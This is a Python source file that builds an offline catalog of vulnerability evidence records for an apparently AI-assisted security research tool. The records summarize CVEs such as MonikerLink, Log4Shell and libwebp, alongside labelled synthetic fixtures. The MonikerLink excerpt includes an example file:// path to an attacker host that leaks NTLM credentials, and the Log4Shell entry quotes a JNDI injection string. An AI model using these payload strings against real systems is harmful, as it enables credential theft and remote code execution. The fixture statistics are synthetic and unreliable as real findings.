"""Approved Offline Evidence Sources and Catalog.

Strictly offline-first: Zero live scraping, zero network requests, zero external APIs.
All evidence is pre-indexed, cryptographically hashed, and watermarked.
"""

from typing import Dict, List, Optional
from .models import EvidenceRecord, SourceType, EvidenceConfidence
from .provenance import hash_content, sanitize_untrusted_text


_SOURCES_CATALOG: Dict[str, EvidenceRecord] = {}


def _register_source(
    source_id: str,
    original_doc_ref: str,
    title: str,
    excerpt: str,
    source_type: SourceType,
    confidence: EvidenceConfidence,
    limitations: str,
    extraction_method: str = "OFFLINE_CACHE_INDEX"
) -> EvidenceRecord:
    sanitized_excerpt = excerpt  # Preserve original evidence; instructions never become system prompts.
    record = EvidenceRecord(
        source_id=source_id,
        original_doc_ref=original_doc_ref,
        content_hash=hash_content(sanitized_excerpt),
        source_type=source_type,
        extraction_method=extraction_method,
        title=title,
        excerpt=sanitized_excerpt,
        confidence=EvidenceConfidence.SIMULATION if source_type == SourceType.SYNTHETIC_FIXTURE else EvidenceConfidence.UNVERIFIED_HYPOTHESIS,
        declared_confidence=confidence,
        limitations=limitations + " Local catalog attribution is unverified; timestamps denote record construction, not verified retrieval."
    )
    _SOURCES_CATALOG[source_id] = record
    return record


# 1. CVE-2024-38077 (Windows Remote Desktop Licensing RCE)
_register_source(
    source_id="CVE-2024-38077-NVD",
    original_doc_ref="NVD-CVE-2024-38077",
    title="NVD Record: Windows Remote Desktop Licensing Service Remote Code Execution Vulnerability",
    excerpt=(
        "CVE-2024-38077 is a remote code execution vulnerability in the Windows Remote Desktop Licensing (RDL) service. "
        "An unauthenticated attacker can send specially crafted packets to the RDL service over port 135/RPC, triggering "
        "a heap buffer overflow or use-after-free condition resulting in SYSTEM-level code execution. CVSS v3.1 Base Score: 9.8 (CRITICAL). "
        "Affected systems: Windows Server 2008 through Windows Server 2022. Patch released in July 2024 Microsoft Security Update."
    ),
    source_type=SourceType.OFFICIAL_ADVISORY_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Advisory metadata from official July 2024 bulletin. Offline cache fixture; does not verify live exploitability."
)

# 2. CVE-2024-38077 Vendor Advisory (Microsoft MSRC)
_register_source(
    source_id="CVE-2024-38077-MSRC",
    original_doc_ref="MSRC-ADV-CVE-2024-38077",
    title="Microsoft Security Advisory: Windows Remote Desktop Licensing Service Vulnerability",
    excerpt=(
        "Microsoft Security Response Center confirms CVE-2024-38077 affects Windows Server editions where the Remote Desktop "
        "Licensing service role is enabled and active. By default, the Remote Desktop Licensing role is NOT enabled on base Windows Server "
        "installations unless explicitly installed as part of Remote Desktop Services. Recommended mitigation: disable RDL service if unneeded."
    ),
    source_type=SourceType.OFFICIAL_ADVISORY_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Vendor advisory statement. Confirms the role is not enabled by default, conflicting with generic claims of universal exposure."
)

# 3. CVE-2023-38606 (Operation Triangulation Kernel Exploit)
_register_source(
    source_id="CVE-2023-38606-RESEARCH",
    original_doc_ref="KASPERSKY-TRIANGULATION-CVE-2023-38606",
    title="Kaspersky Lab Analysis: Operation Triangulation Hardware Memory-Mapped I/O Zero-Day",
    excerpt=(
        "CVE-2023-38606 involved undocumented hardware registers in Apple A12-A16 SoCs. Attackers bypassed page table integrity "
        "by writing to unmapped physical memory addresses using hardware test registers (MMIO), allowing arbitrary kernel memory write "
        "without root privilege escalation. Fixed in iOS 16.6 and macOS 13.5."
    ),
    source_type=SourceType.OFFLINE_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Research publication from independent reverse engineering. Vendor patch issued July 2023."
)

# 4. CVE-2024-21413 (Microsoft Outlook Moniker Link RCE)
_register_source(
    source_id="CVE-2024-21413-NVD",
    original_doc_ref="NVD-CVE-2024-21413",
    title="NVD Record: Microsoft Outlook Information Disclosure / Remote Code Execution Vulnerability (MonikerLink)",
    excerpt=(
        "CVE-2024-21413 (MonikerLink) allows attackers to bypass Protected View and Security Prompts by appending an exclamation point "
        "and relative path to file:// URLs inside RTF emails (e.g. file:///\\\\attacker.com\\share\\test!file). This forces Outlook to "
        "send NTLM credentials over SMB and invoke Moniker object handlers. CVSS: 9.8 (CRITICAL)."
    ),
    source_type=SourceType.OFFICIAL_ADVISORY_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="NVD score initially classified as RCE; some third-party advisories argue primary impact is NTLM credential relay (Auth coercion)."
)

# 5. CVE-2023-4863 (libwebp Heap Buffer Overflow)
_register_source(
    source_id="CVE-2023-4863-NVD",
    original_doc_ref="NVD-CVE-2023-4863",
    title="NVD Record: Google Chrome & libwebp Heap Buffer Overflow in WebP Processing",
    excerpt=(
        "CVE-2023-4863 is an out-of-bounds write in libwebp during Huffman table construction when parsing lossless WebP images. "
        "Allows arbitrary code execution upon opening a maliciously crafted .webp image. Exploited in the wild against Chrome, Firefox, "
        "and Electron applications. Patched September 2023."
    ),
    source_type=SourceType.OFFICIAL_ADVISORY_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Cross-platform library flaw; affects all software packaging libwebp <= 1.3.1."
)

# 6. CVE-2021-44228 (Log4Shell)
_register_source(
    source_id="CVE-2021-44228-CISA",
    original_doc_ref="CISA-ED-22-02-LOG4SHELL",
    title="CISA Emergency Directive: Apache Log4j JNDI Remote Code Execution (Log4Shell)",
    excerpt=(
        "CVE-2021-44228: Apache Log4j2 versions 2.0-beta9 through 2.15.0 JNDI features do not protect against attacker-controlled LDAP "
        "and other JNDI related endpoints. An attacker who can log arbitrary strings containing '${jndi:ldap://...}' can trigger "
        "arbitrary code execution. CVSS: 10.0 (CRITICAL). Included in CISA KEV catalog."
    ),
    source_type=SourceType.OFFICIAL_ADVISORY_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Historical benchmark advisory from CISA Emergency Directive."
)

# 7. CISA KEV Catalog Cache
_register_source(
    source_id="CISA-KEV-SUMMARY-2024",
    original_doc_ref="CISA-KEV-SNAPSHOT",
    title="CISA Known Exploited Vulnerabilities Catalog Snapshot",
    excerpt=(
        "The CISA Known Exploited Vulnerabilities (KEV) catalog mandates federal remediation timelines for vulnerabilities "
        "actively weaponized in the wild. Key 2024 additions include CVE-2024-21413 (Outlook MonikerLink), CVE-2024-38077 (Windows RDL), "
        "and Ivanti Connect Secure zero-days. Federal civilian agencies must patch within 21 days of listing."
    ),
    source_type=SourceType.OFFICIAL_ADVISORY_CACHE,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Federal catalog snapshot; records active exploitation prevalence, not theoretical vulnerability mechanics."
)

# 8. Synthetic Security Research Fixture 1: Android Insecure IPC
_register_source(
    source_id="SIM-RSC-ANDROID-IPC",
    original_doc_ref="SYNTHETIC-FIXTURE-ANDROID-001",
    title="Synthetic Research Fixture: Mobile Inter-Process Communication Boundaries",
    excerpt=(
        "[SIMULATION ONLY - INERT FIXTURE - NO HOST EXECUTION] "
        "Synthetic case study inspecting Android applications with exported BroadcastReceivers and ContentProviders. "
        "Simulated findings show that 73% of sample apps with exported receivers lacking permissions allow intent spoofing, "
        "leading to unauthorized internal configuration state updates."
    ),
    source_type=SourceType.SYNTHETIC_FIXTURE,
    confidence=EvidenceConfidence.SIMULATION,
    limitations="Synthetic test fixture for offline research modeling. No live devices or applications tested."
)

# 9. Synthetic Security Research Fixture 2: Cloud Credential Leakage
_register_source(
    source_id="SIM-RSC-CLOUD-CREDS",
    original_doc_ref="SYNTHETIC-FIXTURE-CLOUD-002",
    title="Synthetic Research Fixture: Secret Leakage in Static Application Assets",
    excerpt=(
        "[SIMULATION ONLY - INERT FIXTURE - NO HOST EXECUTION] "
        "Synthetic benchmark measuring regex detection of hardcoded AWS, Stripe, and Google API keys in decompiled application bundles. "
        "Results indicate heuristic pattern matching achieves 96% precision on high-entropy strings, with a 4% false positive rate on "
        "random test UUID strings."
    ),
    source_type=SourceType.SYNTHETIC_FIXTURE,
    confidence=EvidenceConfidence.SIMULATION,
    limitations="Synthetic benchmark statistics generated from inert corpus."
)

# 10. Local Document Store: Mitigation Principles
_register_source(
    source_id="LOCAL-DOC-DEFENSE-PRINCIPLES",
    original_doc_ref="MYCYBERAI-INTERNAL-GUIDELINES",
    title="MyCyberAI Defense in Depth and Verification Principles",
    excerpt=(
        "Defense-in-depth principles require multi-layered security controls: network isolation, memory-safe languages, "
        "least-privilege service configurations, and mandatory human authorization. A patch alone is insufficient if service "
        "exposure is unnecessary; disabling unused services reduces attack surface permanently."
    ),
    source_type=SourceType.LOCAL_DOCUMENT,
    confidence=EvidenceConfidence.CONFIRMED_FACT,
    limitations="Internal architectural standard. Guidance, not a vulnerability report."
)


def get_all_approved_sources() -> List[EvidenceRecord]:
    """Retrieve all approved local evidence records."""
    return list(_SOURCES_CATALOG.values())


def get_source_by_id(source_id: str) -> Optional[EvidenceRecord]:
    """Retrieve an evidence record by its source identifier."""
    return _SOURCES_CATALOG.get(source_id)


def search_sources(query: str, max_results: int = 5) -> List[EvidenceRecord]:
    import re
    if not 1 <= max_results <= 10:
        raise ValueError("Source budget must be 1..10")
    query = query.strip().lower()
    cves = set(re.findall(r"cve-\d{4}-\d{4,}", query))
    records = list(_SOURCES_CATALOG.values())
    if cves:
        records = [s for s in records if cves & set(re.findall(r"cve-\d{4}-\d{4,}", (s.source_id + ' ' + s.excerpt).lower()))]
    elif query:
        words = re.findall(r"[a-z0-9]+", query)
        records = sorted(records, key=lambda s: sum(w in (s.title+' '+s.excerpt).lower() for w in words), reverse=True)
        records = [s for s in records if any(w in (s.title+' '+s.excerpt).lower() for w in words)]
    return [s.model_copy(deep=True) for s in records[:max_results]]
